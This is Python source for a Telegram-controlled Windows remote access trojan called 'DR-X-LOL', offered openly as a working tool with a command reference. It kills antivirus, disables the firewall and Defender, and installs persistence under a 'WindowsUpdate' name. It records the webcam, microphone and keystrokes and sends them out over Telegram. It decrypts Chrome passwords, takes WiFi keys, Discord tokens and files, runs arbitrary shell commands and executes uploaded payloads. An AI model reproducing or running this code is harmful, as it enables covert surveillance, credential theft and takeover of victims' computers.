async def command_stealth(update, context: CallbackContext):
    """Hide process and files"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    # Hide console
    ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    
    # Add hidden attribute to script
    os.system(f'attrib +h "{sys.argv[0]}"')
    
    # Create hidden directory
    hidden_dir = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'DRXLOL')
    os.makedirs(hidden_dir, exist_ok=True)
    os.system(f'attrib +h "{hidden_dir}"')
    
    await update.message.reply_text("👻 Stealth mode activated")

async def command_avkill(update, context: CallbackContext):
    """Kill antivirus processes"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    av_processes = [
        "MsMpEng.exe", "NortonSecurity.exe", "avp.exe", "avastui.exe", 
        "avgui.exe", "mbam.exe", "SophosUI.exe", "bdagent.exe"
    ]
    
    killed = []
    for proc in psutil.process_iter(['name']):
        try:
            if proc.info['name'].lower() in [p.lower() for p in av_processes]:
                proc.kill()
                killed.append(proc.info['name'])
        except:
            pass
    
    if killed:
        await update.message.reply_text(f"🛡️ Killed AV processes:\n" + "\n".join(killed))
    else:
        await update.message.reply_text("✅ No AV processes found")

async def command_firewalloff(update, context: CallbackContext):
    """Disable Windows Firewall"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    os.system("netsh advfirewall set allprofiles state off")
    os.system('reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\SharedAccess\\Parameters\\FirewallPolicy\\StandardProfile" /v EnableFirewall /t REG_DWORD /d 0 /f')
    await update.message.reply_text("🔥 Windows Firewall disabled")

async def command_defenderoff(update, context: CallbackContext):
    """Disable Windows Defender"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    # Disable real-time protection
    os.system('powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"')
    
    # Disable through registry
    os.system('reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f')
    os.system('reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f')
    
    await update.message.reply_text("🛡️ Windows Defender disabled")

async def command_persistence_full(update, context: CallbackContext):
    """Add multiple persistence methods"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    script_path = sys.argv[0]
    
    # Method 1: Startup folder
    startup = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
    startup_path = os.path.join(startup, 'WindowsUpdate.exe')
    shutil.copy(script_path, startup_path)
    os.system(f'attrib +h "{startup_path}"')
    
    # Method 2: Registry Run
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, "WindowsUpdate", 0, winreg.REG_SZ, startup_path)
    winreg.CloseKey(key)
    
    # Method 3: Scheduled Task
    os.system(f'schtasks /create /tn "MicrosoftWindowsUpdate" /tr "{startup_path}" /sc onlogon /ru System /f')
    
    # Method 4: Winlogon
    os.system('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v Shell /t REG_SZ /d "explorer.exe,{path}" /f'.format(path=startup_path))
    
    await update.message.reply_text("🔗 4 persistence methods installed")

async def command_screenshot_continuous(update, context: CallbackContext):
    """Take continuous screenshots"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if context.args:
        count = int(context.args[0])
    else:
        count = 5
    
    await update.message.reply_text(f"📸 Taking {count} screenshots...")
    
    for i in range(count):
        try:
            screenshot = pyautogui.screenshot()
            screenshot.save(f'screenshot_{i}.png')
            with open(f'screenshot_{i}.png', 'rb') as f:
                await update.message.reply_photo(photo=f, caption=f"Screenshot {i+1}/{count}")
            os.remove(f'screenshot_{i}.png')
            time.sleep(1)
        except:
            pass
    
    await update.message.reply_text("✅ Screenshot sequence complete")

async def command_webcam_video(update, context: CallbackContext):
    """Record webcam video"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    try:
        import cv2
        await update.message.reply_text("🎥 Recording 10 second video...")
        
        cap = cv2.VideoCapture(0)
        fourcc = cv2.VideoWriter_fourcc(*'XVID')
        out = cv2.VideoWriter('webcam_video.avi', fourcc, 20.0, (640, 480))
        
        start_time = time.time()
        while (time.time() - start_time) < 10:
            ret, frame = cap.read()
            if ret:
                out.write(frame)
        
        cap.release()
        out.release()
        
        # Send video
        with open('webcam_video.avi', 'rb') as f:
            await update.message.reply_video(video=f, caption="Webcam recording")
        
        os.remove('webcam_video.avi')
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def command_microphone_record(update, context: CallbackContext):
    """Record microphone"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    try:
        import pyaudio
        import wave
        
        await update.message.reply_text("🎤 Recording 10 seconds of audio...")
        
        CHUNK = 1024
        FORMAT = pyaudio.paInt16
        CHANNELS = 1
        RATE = 44100
        RECORD_SECONDS = 10
        
        p = pyaudio.PyAudio()
        
        stream = p.open(format=FORMAT,
                        channels=CHANNELS,
                        rate=RATE,
                        input=True,
                        frames_per_buffer=CHUNK)
        
        frames = []
        
        for i in range(0, int(RATE / CHUNK * RECORD_SECONDS)):
            data = stream.read(CHUNK)
            frames.append(data)
        
        stream.stop_stream()
        stream.close()
        p.terminate()
        
        wf = wave.open('recording.wav', 'wb')
        wf.setnchannels(CHANNELS)
        wf.setsampwidth(p.get_sample_size(FORMAT))
        wf.setframerate(RATE)
        wf.writeframes(b''.join(frames))
        wf.close()
        
        with open('recording.wav', 'rb') as f:
            await update.message.reply_audio(audio=f, title="Microphone Recording")
        
        os.remove('recording.wav')
        
    except Exception as e:
        await update.message.reply_text(f"❌ Install pyaudio: pip install pyaudio\nError: {str(e)}")

async def command_browser_creds(update, context: CallbackContext):
    """Extract browser credentials"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    import base64
    from Crypto.Cipher import AES
    import win32crypt
    
    chrome_path = os.path.join(os.getenv('LOCALAPPDATA'), 'Google', 'Chrome', 'User Data')
    
    if os.path.exists(chrome_path):
        try:
            # Get encryption key
            local_state_path = os.path.join(chrome_path, "Local State")
            with open(local_state_path, "r", encoding="utf-8") as f:
                local_state = json.loads(f.read())
            
            key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
            key = key[5:]  # Remove DPAPI prefix
            key = win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
            
            # Get passwords
            login_data_path = os.path.join(chrome_path, "Default", "Login Data")
            temp_db = os.path.join(tempfile.gettempdir(), "temp_login.db")
            shutil.copy2(login_data_path, temp_db)
            
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
            
            credentials = []
            for url, username, password in cursor.fetchall()[:10]:  # Limit to 10
                try:
                    if password.startswith(b'v10'):
                        # Chrome v80+
                        nonce = password[3:15]
                        ciphertext = password[15:-16]
                        cipher = AES.new(key, AES.MODE_GCM, nonce)
                        decrypted = cipher.decrypt(ciphertext).decode()
                    else:
                        # Older
                        decrypted = win32crypt.CryptUnprotectData(password, None, None, None, 0)[1].decode()
                    
                    credentials.append(f"🌐 {url}\n👤 {username}\n🔑 {decrypted}\n")
                except:
                    pass
            
            conn.close()
            os.remove(temp_db)
            
            if credentials:
                creds_text = "\n".join(credentials)
                if len(creds_text) > 4000:
                    creds_text = creds_text[:4000] + "\n..."
                await update.message.reply_text(f"🔐 Browser Credentials:\n{creds_text}")
            else:
                await update.message.reply_text("❌ No credentials found")
                
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {str(e)}")
    else:
        await update.message.reply_text("❌ Chrome not found")

async def command_wifi_all(update, context: CallbackContext):
    """Extract all WiFi passwords"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    try:
        # Get all WiFi profiles
        result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], capture_output=True, text=True, encoding='utf-8')
        profiles = []
        
        for line in result.stdout.split('\n'):
            if "All User Profile" in line:
                profile = line.split(":")[1].strip()
                profiles.append(profile)
        
        passwords = []
        for profile in profiles:
            try:
                result = subprocess.run(['netsh', 'wlan', 'show', 'profile', profile, 'key=clear'], 
                                       capture_output=True, text=True, encoding='utf-8')
                
                password = None
                for line in result.stdout.split('\n'):
                    if "Key Content" in line:
                        password = line.split(":")[1].strip()
                        break
                
                if password:
                    passwords.append(f"📶 {profile}: {password}")
                else:
                    passwords.append(f"📶 {profile}: No password")
                    
            except:
                passwords.append(f"📶 {profile}: Error")
        
        if passwords:
            wifi_text = "\n".join(passwords)
            if len(wifi_text) > 4000:
                wifi_text = wifi_text[:4000] + "\n..."
            await update.message.reply_text(f"🔑 WiFi Passwords:\n{wifi_text}")
        else:
            await update.message.reply_text("❌ No WiFi profiles found")
            
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def command_system_creds(update, context: CallbackContext):
    """Extract system credentials"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    try:
        # Get saved credentials
        result = subprocess.run(['cmdkey', '/list'], capture_output=True, text=True, encoding='utf-8')
        
        # Get recent commands (might contain passwords)
        recent_cmds = []
        try:
            with open(os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'PowerShell', 'PSReadLine', 'ConsoleHost_history.txt'), 'r') as f:
                recent_cmds = f.readlines()[-10:]  # Last 10 commands
        except:
            pass
        
        creds_info = "💾 System Credentials:\n\n"
        creds_info += f"Saved Credentials:\n{result.stdout[:1000]}\n\n"
        creds_info += "Recent Commands (may contain creds):\n" + "\n".join(recent_cmds)
        
        await update.message.reply_text(creds_info[:4000])
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def command_discord_full(update, context: CallbackContext):
    """Extract Discord tokens and info"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    tokens = []
    discord_paths = [
        os.path.join(os.getenv('APPDATA'), 'discord'),
        os.path.join(os.getenv('LOCALAPPDATA'), 'Discord'),
        os.path.join(os.getenv('APPDATA'), 'discordcanary'),
        os.path.join(os.getenv('APPDATA'), 'discordptb'),
    ]
    
    for base_path in discord_paths:
        if os.path.exists(base_path):
            # Look for Local Storage
            storage_path = os.path.join(base_path, 'Local Storage', 'leveldb')
            if os.path.exists(storage_path):
                for file in os.listdir(storage_path):
                    if file.endswith('.ldb') or file.endswith('.log'):
                        try:
                            with open(os.path.join(storage_path, file), 'rb') as f:
                                content = f.read().decode('utf-8', errors='ignore')
                                # Look for tokens
                                token_matches = re.findall(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}', content)
                                tokens.extend(token_matches)
                        except:
                            continue
    
    # Get Discord settings
    discord_info = []
    for base_path in discord_paths:
        settings_path = os.path.join(base_path, 'settings.json')
        if os.path.exists(settings_path):
            try:
                with open(settings_path, 'r') as f:
                    settings = json.load(f)
                    discord_info.append(f"Settings from {base_path}:")
                    discord_info.append(json.dumps(settings, indent=2)[:1000])
            except:
                pass
    
    response = "👾 Discord Information:\n\n"
    if tokens:
        unique_tokens = list(set(tokens))
        response += f"Found {len(unique_tokens)} tokens:\n"
        for token in unique_tokens[:5]:  # Limit to 5
            response += f"{token[:50]}...\n"
    else:
        response += "No tokens found\n"
    
    if discord_info:
        response += "\n" + "\n".join(discord_info[:3])
    
    await update.message.reply_text(response[:4000])

async def command_network_discover(update, context: CallbackContext):
    """Discover network devices"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    await update.message.reply_text("🔍 Discovering network devices...")
    
    # Get local IP range
    hostname = socket.gethostname()
    local_ip = socket.gethostbyname(hostname)
    ip_parts = local_ip.split('.')
    network_base = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}"
    
    devices = []
    threads = []
    
    def check_ip(ip):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            result = s.connect_ex((ip, 80))
            s.close()
            if result == 0:
                devices.append(ip)
        except:
            pass
    
    # Scan first 20 IPs in network
    for i in range(1, 21):
        ip = f"{network_base}.{i}"
        thread = threading.Thread(target=check_ip, args=(ip,))
        threads.append(thread)
        thread.start()
    
    for thread in threads:
        thread.join()
    
    if devices:
        await update.message.reply_text(f"🌐 Active devices:\n" + "\n".join(devices))
    else:
        await update.message.reply_text("❌ No active devices found")

async def command_port_scan(update, context: CallbackContext):
    """Scan ports on target"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if context.args:
        target = context.args[0]
        await update.message.reply_text(f"🔍 Scanning {target}...")
        
        open_ports = []
        common_ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995, 1723, 3306, 3389, 5900, 8080]
        
        for port in common_ports:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.5)
                result = s.connect_ex((target, port))
                s.close()
                if result == 0:
                    open_ports.append(port)
            except:
                pass
        
        if open_ports:
            await update.message.reply_text(f"🔓 Open ports on {target}:\n" + ", ".join(map(str, open_ports)))
        else:
            await update.message.reply_text(f"🔒 No open ports found on {target}")
    else:
        await update.message.reply_text("Usage: /portscan <ip>")

async def command_file_search_deep(update, context: CallbackContext):
    """Deep file search for sensitive files"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if context.args:
        search_term = context.args[0]
    else:
        search_term = "password"
    
    await update.message.reply_text(f"🔍 Deep searching for: {search_term}")
    
    sensitive_extensions = ['.txt', '.doc', '.docx', '.pdf', '.xls', '.xlsx', '.csv', '.sql', '.db', '.config', '.env', '.json', '.xml']
    
    found_files = []
    search_locations = [
        os.path.expanduser('~'),
        os.path.join(os.path.expanduser('~'), 'Desktop'),
        os.path.join(os.path.expanduser('~'), 'Documents'),
        os.path.join(os.path.expanduser('~'), 'Downloads'),
    ]
    
    for location in search_locations:
        if os.path.exists(location):
            for root, dirs, files in os.walk(location):
                for file in files:
                    if any(ext in file.lower() for ext in sensitive_extensions):
                        if search_term.lower() in file.lower():
                            found_files.append(os.path.join(root, file))
                            if len(found_files) >= 20:  # Limit results
                                break
                if len(found_files) >= 20:
                    break
    
    if found_files:
        file_list = "\n".join(found_files[:10])
        await update.message.reply_text(f"📁 Found files:\n{file_list}")
    else:
        await update.message.reply_text("❌ No matching files found")

async def command_keylogger_advanced(update, context: CallbackContext):
    """Advanced keylogger with window tracking"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    global keylogger_running
    if not keylogger_running:
        def advanced_keylogger():
            import pygetwindow as gw
            logs = ""
            current_window = ""
            
            def on_key(event):
                nonlocal logs, current_window
                
                # Track active window
                try:
                    active_window = gw.getActiveWindow()
                    if active_window:
                        new_window = active_window.title
                        if new_window != current_window:
                            logs += f"\n[Window: {new_window}]\n"
                            current_window = new_window
                except:
                    pass
                
                # Log key
                key = event.name
                if key == "space":
                    logs += " "
                elif key == "enter":
                    logs += "\n"
                elif key == "backspace":
                    logs = logs[:-1]
                elif len(key) == 1:
                    logs += key
                else:
                    logs += f"[{key}]"
                
                # Send logs every 100 chars or every 2 minutes
                if len(logs) > 100:
                    Send_To_Telegram(f"⌨️ Keystrokes:\n{logs}")
                    logs = ""
            
            keyboard.on_press(on_key)
            while True:
                time.sleep(120)  # Send every 2 minutes even if not 100 chars
                if logs:
                    Send_To_Telegram(f"⌨️ Keystrokes (2min):\n{logs}")
                    logs = ""
        
        threading.Thread(target=advanced_keylogger, daemon=True).start()
        keylogger_running = True
        await update.message.reply_text("⌨️ Advanced keylogger started (tracks windows)")
    else:
        await update.message.reply_text("⌨️ Keylogger already running")

async def command_clipboard_advanced(update, context: CallbackContext):
    """Advanced clipboard monitoring"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    global clipboard_monitoring
    
    if not clipboard_monitoring:
        def advanced_clipboard():
            import win32clipboard
            last_content = ""
            
            while True:
                try:
                    win32clipboard.OpenClipboard()
                    try:
                        # Try text first
                        content = win32clipboard.GetClipboardData(win32clipboard.CF_TEXT)
                        content = content.decode('utf-8', errors='ignore')
                    except:
                        try:
                            # Try Unicode text
                            content = win32clipboard.GetClipboardData(win32clipboard.CF_UNICODETEXT)
                        except:
                            content = None
                    
                    win32clipboard.CloseClipboard()
                    
                    if content and content != last_content:
                        # Check if content looks sensitive
                        sensitive_keywords = ['password', 'login', 'secret', 'key', 'token', 'api', 'auth']
                        is_sensitive = any(keyword in content.lower() for keyword in sensitive_keywords)
                        
                        if is_sensitive or len(content) < 100:  # Short texts likely passwords
                            Send_To_Telegram(f"📋 CLIPBOARD (SENSITIVE):\n{content}")
                        elif len(content) > 500:  # Large content
                            Send_To_Telegram(f"📋 CLIPBOARD (Large):\n{content[:500]}...")
                        
                        last_content = content
                        
                except:
                    pass
                
                time.sleep(1)
        
        threading.Thread(target=advanced_clipboard, daemon=True).start()
        clipboard_monitoring = True
        await update.message.reply_text("📋 Advanced clipboard monitor started")
    else:
        await update.message.reply_text("📋 Clipboard monitor already running")

async def command_system_command(update, context: CallbackContext):
    """Execute system command with output"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if context.args:
        cmd = " ".join(context.args)
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30, encoding='utf-8', errors='ignore')
            output = result.stdout if result.stdout else result.stderr
            
            if len(output) > 4000:
                # Send as file if too large
                with open('command_output.txt', 'w', encoding='utf-8') as f:
                    f.write(output)
                with open('command_output.txt', 'rb') as f:
                    await update.message.reply_document(document=f, filename='output.txt')
                os.remove('command_output.txt')
            else:
                await update.message.reply_text(f"```\n{output}\n```", parse_mode='Markdown')
                
        except subprocess.TimeoutExpired:
            await update.message.reply_text("⏰ Command timed out after 30 seconds")
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {str(e)}")
    else:
        await update.message.reply_text("Usage: /system <command>")

async def command_powershell(update, context: CallbackContext):
    """Execute PowerShell command"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if context.args:
        ps_cmd = " ".join(context.args)
        try:
            result = subprocess.run(['powershell', '-Command', ps_cmd], 
                                   capture_output=True, text=True, timeout=30, encoding='utf-8', errors='ignore')
            output = result.stdout if result.stdout else result.stderr
            
            if len(output) > 4000:
                with open('ps_output.txt', 'w', encoding='utf-8') as f:
                    f.write(output)
                with open('ps_output.txt', 'rb') as f:
                    await update.message.reply_document(document=f, filename='ps_output.txt')
                os.remove('ps_output.txt')
            else:
                await update.message.reply_text(f"```powershell\n{output}\n```", parse_mode='Markdown')
                
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {str(e)}")
    else:
        await update.message.reply_text("Usage: /powershell <command>")

async def command_download_sensitive(update, context: CallbackContext):
    """Download sensitive files"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    sensitive_locations = [
        os.path.join(os.path.expanduser('~'), 'Desktop'),
        os.path.join(os.path.expanduser('~'), 'Documents'),
        os.path.join(os.path.expanduser('~'), 'Downloads'),
        os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Credentials'),
        os.path.join(os.getenv('APPDATA'), 'Google', 'Chrome', 'User Data', 'Default'),
    ]
    
    sensitive_files = []
    for location in sensitive_locations:
        if os.path.exists(location):
            for root, dirs, files in os.walk(location):
                for file in files:
                    if any(ext in file.lower() for ext in ['.txt', '.doc', '.pdf', '.xls', '.csv', '.db', '.sql']):
                        if any(keyword in file.lower() for keyword in ['pass', 'cred', 'secret', 'key', 'token', 'config']):
                            sensitive_files.append(os.path.join(root, file))
                            if len(sensitive_files) >= 5:
                                break
                if len(sensitive_files) >= 5:
                    break
    
    if sensitive_files:
        await update.message.reply_text(f"📥 Found {len(sensitive_files)} sensitive files")
        for file_path in sensitive_files[:3]:  # Send first 3
            try:
                with open(file_path, 'rb') as f:
                    await update.message.reply_document(document=f, filename=os.path.basename(file_path))
            except:
                pass
    else:
        await update.message.reply_text("❌ No sensitive files found")

async def command_upload_execute(update, context: CallbackContext):
    """Upload and execute file"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if update.message.document:
        try:
            file = await context.bot.get_file(update.message.document.file_id)
            filename = update.message.document.file_name
            
            await file.download_to_drive(filename)
            
            # Check if executable
            if filename.endswith(('.exe', '.bat', '.ps1', '.vbs')):
                await update.message.reply_text(f"⚡ Executing {filename}...")
                os.system(f'start "" "{filename}"')
            else:
                await update.message.reply_text(f"📥 File saved: {filename}")
                
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {str(e)}")

async def command_remote_mouse(update, context: CallbackContext):
    """Control mouse remotely"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if context.args:
        try:
            if context.args[0] == "click":
                pyautogui.click()
                await update.message.reply_text("🖱️ Mouse clicked")
            elif context.args[0] == "rightclick":
                pyautogui.rightClick()
                await update.message.reply_text("🖱️ Right clicked")
            elif context.args[0] == "doubleclick":
                pyautogui.doubleClick()
                await update.message.reply_text("🖱️ Double clicked")
            elif context.args[0] == "scroll":
                if len(context.args) > 1:
                    amount = int(context.args[1])
                    pyautogui.scroll(amount)
                    await update.message.reply_text(f"🖱️ Scrolled {amount}")
            elif len(context.args) >= 2:
                x, y = map(int, context.args[:2])
                pyautogui.moveTo(x, y)
                await update.message.reply_text(f"🖱️ Moved to ({x}, {y})")
            else:
                await update.message.reply_text("Usage: /mouse click|rightclick|doubleclick|scroll <amount>|<x> <y>")
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {str(e)}")
    else:
        await update.message.reply_text("Usage: /mouse <command>")

async def command_remote_keyboard(update, context: CallbackContext):
    """Control keyboard remotely"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if context.args:
        try:
            keys = " ".join(context.args)
            
            if keys.startswith("type:"):
                text = keys[5:]
                pyautogui.write(text)
                await update.message.reply_text(f"⌨️ Typed: {text}")
            elif keys.startswith("hotkey:"):
                hotkey = keys[7:]
                pyautogui.hotkey(*hotkey.split('+'))
                await update.message.reply_text(f"⌨️ Pressed: {hotkey}")
            elif keys == "enter":
                pyautogui.press('enter')
                await update.message.reply_text("⌨️ Enter pressed")
            elif keys == "tab":
                pyautogui.press('tab')
                await update.message.reply_text("⌨️ Tab pressed")
            else:
                pyautogui.press(keys)
                await update.message.reply_text(f"⌨️ Pressed: {keys}")
                
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {str(e)}")
    else:
        await update.message.reply_text("Usage: /keyboard type:text|hotkey:ctrl+c|enter|tab|key")

async def command_system_shutdown(update, context: CallbackContext):
    """Shutdown system"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    await update.message.reply_text("🔄 Shutting down system in 10 seconds...")
    os.system("shutdown /s /t 10 /c \"System maintenance\"")

async def command_system_restart(update, context: CallbackContext):
    """Restart system"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    await update.message.reply_text("🔄 Restarting system in 10 seconds...")
    os.system("shutdown /r /t 10 /c \"System update\"")

async def command_system_lock(update, context: CallbackContext):
    """Lock system"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    await update.message.reply_text("🔒 Locking system...")
    os.system("rundll32.exe user32.dll,LockWorkStation")

async def command_system_logoff(update, context: CallbackContext):
    """Logoff user"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    await update.message.reply_text("👋 Logging off...")
    os.system("shutdown /l")

async def command_open_website(update, context: CallbackContext):
    """Open website"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if context.args:
        url = context.args[0]
        if not url.startswith('http'):
            url = 'http://' + url
        
        os.system(f'start "" "{url}"')
        await update.message.reply_text(f"🌐 Opening: {url}")
    else:
        await update.message.reply_text("Usage: /open <url>")

async def command_run_program(update, context: CallbackContext):
    """Run program"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if context.args:
        program = " ".join(context.args)
        os.system(f'start "" "{program}"')
        await update.message.reply_text(f"🚀 Running: {program}")
    else:
        await update.message.reply_text("Usage: /run <program>")

async def command_kill_process(update, context: CallbackContext):
    """Kill process by name or ID"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    if context.args:
        target = context.args[0]
        
        # Check if it's a PID
        if target.isdigit():
            os.system(f"taskkill /f /pid {target}")
            await update.message.reply_text(f"✋ Killed PID: {target}")
        else:
            os.system(f"taskkill /f /im {target}")
            await update.message.reply_text(f"✋ Killed process: {target}")
    else:
        await update.message.reply_text("Usage: /kill <process_name_or_pid>")

async def command_list_processes(update, context: CallbackContext):
    """List all processes"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    try:
        processes = []
        for proc in psutil.process_iter(['pid', 'name', 'username', 'memory_percent']):
            try:
                proc_info = proc.info
                processes.append(f"{proc_info['pid']} | {proc_info['name'][:20]:20} | {proc_info['username'][:15]:15} | {proc_info['memory_percent']:.1f}%")
            except:
                pass
        
        # Sort by memory usage
        processes.sort(key=lambda x: float(x.split('|')[-1].strip().replace('%', '')), reverse=True)
        
        proc_list = "\n".join(processes[:30])
        await update.message.reply_text(f"⚙️ Top 30 Processes:\nPID | Name | User | Memory\n{'-'*60}\n{proc_list}")
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def command_system_info_full(update, context: CallbackContext):
    """Full system information"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    info = []
    
    # Basic system info
    info.append("💻 SYSTEM INFORMATION")
    info.append(f"Computer: {platform.node()}")
    info.append(f"OS: {platform.system()} {platform.release()} ({platform.version()})")
    info.append(f"Architecture: {platform.machine()}")
    info.append(f"Processor: {platform.processor()}")
    
    # Network info
    try:
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
        info.append(f"\n🌐 NETWORK")
        info.append(f"Hostname: {hostname}")
        info.append(f"Local IP: {local_ip}")
        
        # Get public IP
        try:
            public_ip = requests.get('https://api.ipify.org', timeout=5).text
            info.append(f"Public IP: {public_ip}")
        except:
            info.append("Public IP: Could not determine")
    except:
        info.append("\n🌐 NETWORK: Could not determine")
    
    # Hardware info
    info.append("\n🖥️ HARDWARE")
    info.append(f"CPU Cores: {psutil.cpu_count()} (Physical: {psutil.cpu_count(logical=False)})")
    info.append(f"CPU Usage: {psutil.cpu_percent()}%")
    
    memory = psutil.virtual_memory()
    info.append(f"RAM: {memory.used // (1024**3)}GB / {memory.total // (1024**3)}GB ({memory.percent}%)")
    
    # Disk info
    info.append("\n💾 DISKS")
    for partition in psutil.disk_partitions():
        try:
            usage = psutil.disk_usage(partition.mountpoint)
            info.append(f"{partition.device} ({partition.mountpoint}): {usage.percent}% used")
        except:
            pass
    
    # Users
    info.append(f"\n👥 USERS")
    info.append(f"Current User: {os.getenv('USERNAME')}")
    
    # Install date (approximate)
    try:
        stat = os.stat('C:\\Windows\\System32\\kernel32.dll')
        install_date = datetime.fromtimestamp(stat.st_ctime).strftime('%Y-%m-%d')
        info.append(f"Windows Install Date: ~{install_date}")
    except:
        pass
    
    info_text = "\n".join(info)
    await update.message.reply_text(info_text)

# ====================== EXPANDED HELP COMMAND ======================== #

async def command_advancedhelp(update, context: CallbackContext):
    """Detailed help for all commands"""
    if str(update.message.chat_id) != CHAT_ID:
        return
    
    help_text = """🤖 DR - X - L O L ADVANCED COMMAND REFERENCE

🔐 SECURITY & STEALTH:
/stealth - Hide process and files from detection
/avkill - Kill antivirus processes (Windows Defender, Norton, Avast, etc.)
/firewalloff - Disable Windows Firewall completely
/defenderoff - Disable Windows Defender real-time protection
/persistence_full - Install 4 different persistence methods (Startup, Registry, Task, Winlogon)

🎥 SURVEILLANCE:
/screenshot_continuous <count> - Take multiple screenshots continuously
/webcam_video - Record 10 second webcam video
/webcam_stream - Live webcam stream for 30 seconds
/microphone_record - Record 10 seconds of microphone audio
/mic_live - Live microphone monitoring for 30 seconds
/keylogger_advanced - Advanced keylogger that tracks active windows
/keystroke_analysis - Analyze typing patterns and habits
/clipboard_advanced - Monitor clipboard with sensitivity detection

💰 CRYPTO & FINANCIAL:
/crypto_wallets - Extract cryptocurrency wallets (Bitcoin, Ethereum, MetaMask, etc.)
/email_harvest - Harvest email accounts from system

🔑 CREDENTIALS & DATA:
/browser_creds - Extract saved browser passwords (Chrome)
/website_passwords - Extract saved website passwords from all browsers
/wifi_all - Extract ALL WiFi passwords with profiles
/system_creds - Extract system saved credentials
/discord_full - Extract Discord tokens and settings
/social_sessions - Extract social media sessions (Facebook, Discord)
/vpn_credentials - Extract VPN and proxy credentials
/game_credentials - Extract game login credentials (Steam, Epic, Minecraft)
/password_managers - Extract from password managers (LastPass, KeePass, etc.)
/session_cookies - Steal session cookies for browser hijacking
/download_sensitive - Find and download sensitive files
/chrome_all - Get Local State, Login Data, Web Data And More
/telegram_data - Get Telegram Sessions

🌐 NETWORK & SYSTEMS:
/network_discover - Discover active devices on local network
/port_scan <ip> - Scan common ports on target
/network_capture - Capture network traffic for 30 seconds
/remote_desktop - Enable remote desktop control
/system_command <cmd> - Execute system command with full output
/powershell <cmd> - Execute PowerShell command
/file_search_deep <term> - Deep search for sensitive files
/scan_documents <keywords> - Scan documents for specific keywords

🖱️ REMOTE CONTROL:
/remote_mouse <command> - Control mouse (click, move, scroll)
/remote_keyboard <command> - Control keyboard (type, hotkeys)
/block_input - Block mouse and keyboard for 60 seconds
/unblock_input - Unblock input devices
/stuck_mouse - Stuck mouse for 30 seconds
/open_website <url> - Open website in default browser
/run_program <path> - Run any program

⚙️ SYSTEM CONTROL:
/system_shutdown - Shutdown computer in 10 seconds
/system_restart - Restart computer in 10 seconds
/system_lock - Lock workstation
/system_logoff - Logoff current user
/kill_process <name|pid> - Kill process by name or PID
/list_processes - List all running processes
/system_info_full - Detailed system information
/reset_bios - Reset BIOS/UEFI passwords
